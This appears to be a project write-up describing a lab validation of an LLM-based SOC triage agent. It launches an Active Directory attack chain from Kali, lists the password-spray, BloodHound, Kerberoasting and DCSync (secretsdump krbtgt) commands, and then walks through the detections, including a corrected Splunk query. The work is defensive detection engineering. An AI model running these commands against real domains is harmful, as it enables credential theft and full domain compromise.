# Live validation: running the pipeline against a real attack

Everything else in this folder describes how the triage agent is built. This is the run where I pointed it at my own lab, launched the full attack chain from Kali, and let the agent triage what landed in Splunk. It is the proof that the pipeline works on real telemetry, not just on the recorded fixtures.

Lab IPs here are sanitized to the `192.168.56.0/24` range to match the committed `inventory.json`. In my own lab they are different, and the real connection details live in gitignored files.

## The setup

| Machine | Role | IP |
|---|---|---|
| kali | attacker | 192.168.56.50 |
| DC01 | Domain Controller, lab.local | 192.168.56.20 |
| splunk01 | Splunk, receiving DC01's forwarded logs | 192.168.56.10 |
| MacBook | runs the triage agent and Ollama (llama3.2:3b) | — |

Before attacking I ran `python3 triage_agent.py --check`. It confirmed Splunk was reachable, DC01's forwarder was sending events, and each event code the detections need was arriving. It also caught two auditing gaps: failed-logon auditing and Directory Service Access auditing were off, so I turned both on with `auditpol` on DC01. Without the second one, DCSync would never have produced a 4662 at all.

## The attack chain

Four attacks from Kali, each one a stage of a real intrusion. The password is held in a shell variable so it stays out of the commands.

```
# 1. Password spray - one password across many accounts (-> 4625 / 4624)
nxc smb 192.168.56.20 -u users.txt -p "$SPRAYPW" --continue-on-success

# 2. BloodHound enumeration (-> 4799)
bloodhound-python -u jsmith -p "$SPRAYPW" -d lab.local -ns 192.168.56.20 -c All

# 3. Kerberoasting (-> 4769, RC4)
impacket-GetUserSPNs lab.local/jsmith:"$SPRAYPW" -dc-ip 192.168.56.20 -request

# 4. DCSync (-> 4662)
impacket-secretsdump lab.local/jsmith:"$SPRAYPW"@192.168.56.20 -just-dc-user krbtgt
```

The spray found valid passwords for two accounts, the Kerberoast pulled RC4 tickets for two service accounts, and the DCSync dumped the krbtgt hash. That last one is full domain compromise: whoever holds the krbtgt hash can forge Kerberos tickets for any account.

## The result

```
[CRITICAL] CASE-...  True Positive  score=100  conf=0.90
actor: jsmith   chain: T1110.003 -> T1558.003 -> T1003.006
Multi-stage campaign using password spray, Kerberoasting, and DCSync to compromise domain.
```

The agent pulled the detections from Splunk, tied them into one case by the shared actor, scored it Critical, and the local model wrote the incident report with a True Positive verdict at 0.90 confidence. Three separate attacks became one incident with a kill-chain timeline, which is what I would want on a real shift instead of three disconnected alerts.

Two parts of the triage stood out. The agent confirmed the compromise rather than guessing: it saw the sprayed accounts fail and then log on successfully from the same Kali address, which is the difference between "someone tried passwords" and "someone got in." It also saw nine ANONYMOUS LOGON sessions from the attacker and excluded them from the compromise check, because those are SMB null-session noise, not a person authenticating. That is the same false positive I documented earlier in the lab, handled on its own this time.

## The detection that missed, and the fix

DCSync did not fire on the first run, even though the attack succeeded. This is the part I am most glad happened, because tracing it is the actual work.

The 4662 events were in Splunk. My detection just did not match them. It was written like this:

```
EventCode=4662 ... Properties="*1131f6aa-9c07-11d1-f79f-00c04fc2dcd2*"
```

That matches the replication-rights GUID inside the parsed `Properties` field. The problem is that Splunk had flattened that field to the single value `Control Access`. The GUID that actually identifies DCSync was in the raw event, not in the parsed field, so the filter matched nothing. I was searching the label instead of the body.

Looking at the raw event made it obvious:

```
Access Mask:   0x100
Properties:    Control Access
    {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}   <- DS-Replication-Get-Changes
    {19195a5b-6da0-11d0-afd3-00c04fd930c9}   <- the domain root object
```

The fix was to match the GUID as a bare full-text term so Splunk searches the raw event:

```
EventCode=4662 ... ("1131f6aa-9c07-11d1-f79f-00c04fc2dcd2" OR "1131f6ad-..." OR "89e95b76-...") NOT Account_Name="*$"
```

The `NOT Account_Name="*$"` keeps the DC's own machine account out, since a domain controller replicating is normal and a user account replicating is not. I re-ran the agent against the same window, with no new attack, and the case came back with all three techniques correlated: spray, Kerberoasting, and DCSync.

## A known gap

The BloodHound enumeration did not raise an alert. It generated four 4799 events and my detection needs five. The reason is that `bloodhound-python` collects over LDAP, and 4799 is produced by the older SAMR path, so it barely registers. `SharpHound` run from a Windows host would generate far more. I left the threshold where it is rather than lowering it to catch my own run, which would be tuning the detection to the test instead of to reality. Catching LDAP-based enumeration properly needs different telemetry, and that is a later addition.

## What this proves

The pipeline runs end to end on live data: real attacks, real Splunk events, real correlation, a real model verdict, and an incident report I could hand to a Tier-1 analyst. The recorded fixtures in this repo are synthetic and shaped to match this run, so anyone can replay the behavior without my lab. The run above is the evidence that the synthetic path reflects something real.
